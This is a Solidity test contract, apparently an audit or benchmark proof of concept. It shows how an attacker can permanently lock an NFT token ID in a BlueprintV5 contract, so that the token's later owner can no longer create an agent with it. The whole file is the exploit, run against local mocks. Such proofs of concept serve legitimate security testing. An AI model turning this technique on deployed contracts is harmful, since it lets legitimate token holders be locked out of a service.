// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L00_r1 is ExhibitHarness {
    MockERC721 nft;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);
    address charlie = address(0xC4A7);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(alice);
        _victim(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        // probe1: Charlie creates agent with fresh token 456 -> succeeds
        nft.mint(charlie, 456);
        bytes memory data1 = abi.encodeWithSelector(
            BlueprintV5.createAgentWithNFT.selector,
            keccak256("proj1"), "proposal", address(0), "url", uint256(456)
        );
        vm.prank(charlie);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), data1);
        assertTrue(okBefore, "probe before failed");

        // attack: Alice creates agent with token 123, locking nftTokenIdMap[123]=Pickup
        nft.mint(alice, 123);
        vm.prank(alice);
        blueprint.createAgentWithNFT(keccak256("projA"), "proposal", address(0), "url", 123);

        // transfer NFT 123 to Bob (mock mint overwrites owner)
        nft.mint(bob, 123);

        // probe2: Bob creates agent with token 123 -> must revert
        bytes memory data2 = abi.encodeWithSelector(
            BlueprintV5.createAgentWithNFT.selector,
            keccak256("projB"), "proposal", address(0), "url", uint256(123)
        );
        vm.prank(bob);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), data2);
        assertFalse(okAfter, "probe after should revert");
    }
}
